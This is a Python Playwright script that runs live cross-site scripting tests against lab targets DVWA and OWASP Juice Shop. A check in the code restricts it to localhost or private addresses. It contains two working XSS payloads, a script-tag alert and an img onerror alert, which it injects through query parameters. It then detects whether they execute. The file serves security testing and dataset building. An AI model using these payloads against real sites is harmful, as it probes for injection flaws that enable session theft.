import asyncio
import ipaddress
from urllib.parse import urlparse, urljoin, quote

from playwright.async_api import async_playwright


def validate_local_target(url):
    """Allow only localhost or private lab targets."""

    parsed = urlparse(url)

    if parsed.scheme not in ("http", "https"):
        raise ValueError("Target must use HTTP or HTTPS.")

    hostname = parsed.hostname

    if not hostname:
        raise ValueError("Invalid target URL.")

    if hostname == "localhost" or hostname.endswith(".local"):
        return

    try:
        address = ipaddress.ip_address(hostname)

        if address.is_private or address.is_loopback:
            return

    except ValueError:
        pass

    raise ValueError(
        "For this demo, use localhost or a private lab IP address."
    )


async def scan_target_async(target, base_url):
    """Run a targeted live XSS test against a lab application."""

    validate_local_target(base_url)

    target = target.lower().strip()

    if target not in ("dvwa", "juice_shop"):
        raise ValueError("Target must be dvwa or juice_shop.")

    results = []

    async with async_playwright() as playwright:
        browser = await playwright.firefox.launch(
            headless=False
        )

        context = await browser.new_context()
        page = await context.new_page()

        dialog_messages = []

        async def handle_dialog(dialog):
            dialog_messages.append(dialog.message)
            await dialog.dismiss()

        page.on("dialog", handle_dialog)

        # ---------------------------------------------
        # DVWA reflected XSS
        # ---------------------------------------------
        if target == "dvwa":

            base_url = base_url.rstrip("/") + "/"

            await page.goto(
                base_url,
                wait_until="domcontentloaded"
            )

            print("\nDVWA is open in Firefox.")
            print("Log in to DVWA in the browser.")
            print("Set DVWA Security to Low for this test.")
            input("Press Enter after you are ready...")

            payload = (
                "<script>alert('LIVE_XSS_DVWA')</script>"
            )

            endpoint = urljoin(
                base_url,
                "vulnerabilities/xss_r/"
            )

            test_url = (
                endpoint
                + "?name="
                + quote(payload, safe="")
            )

            test_id = "LIVE_DVWA_REFLECTED_001"
            xss_type = "Reflected"

        # ---------------------------------------------
        # OWASP Juice Shop search XSS test
        # ---------------------------------------------
        else:

            payload = (
                "<img src=x "
                "onerror=alert('LIVE_XSS_JUICE')>"
            )

            test_url = (
                base_url.rstrip("/")
                + "/#/search?q="
                + quote(payload, safe="")
            )

            test_id = "LIVE_JUICE_SEARCH_001"
            xss_type = "DOM"

        print(f"\nTesting {target}...")
        print(f"Test URL: {test_url}")

        await page.goto(
            test_url,
            wait_until="domcontentloaded",
            timeout=30000
        )

        # Give client-side JavaScript time to run
        await page.wait_for_timeout(2000)

        body_text = await page.locator("body").inner_text()
        rendered_html = await page.content()

        execution_confirmed = any(
            marker in message
            for message in dialog_messages
            for marker in (
                "LIVE_XSS_DVWA",
                "LIVE_XSS_JUICE"
            )
        )

        # The marker may be present in an injected script/attribute rather
        # than visible body text. Check the rendered DOM as well as text.
        payload_reflected = (
            "LIVE_XSS_DVWA" in body_text
            or "LIVE_XSS_JUICE" in body_text
            or "LIVE_XSS_DVWA" in rendered_html
            or "LIVE_XSS_JUICE" in rendered_html
        )

        if execution_confirmed:
            evidence = (
                "A JavaScript alert containing the test "
                "marker was triggered in the browser."
            )
        elif payload_reflected:
            evidence = (
                "The test marker appeared in the page, "
                "but JavaScript execution was not confirmed."
            )
        else:
            evidence = (
                "The test marker was not found in the page "
                "and no matching JavaScript alert was observed."
            )

        print(f"Execution confirmed: {execution_confirmed}")
        print(f"Payload reflected: {payload_reflected}")
        print(f"Evidence: {evidence}")

        results.append({
            "test_id": test_id,
            "source": target,
            "xss_type": xss_type,
            "endpoint": test_url,
            "payload": payload,
            "live_evidence": evidence,
            "browser_execution_confirmed": (
                execution_confirmed
            ),
            "payload_reflected": payload_reflected,
            "code_snippet": "",
        })

        await browser.close()

    return results


def scan_target(target, base_url):
    """Synchronous entry point used by run_dataset.py."""
    return asyncio.run(scan_target_async(target, base_url))
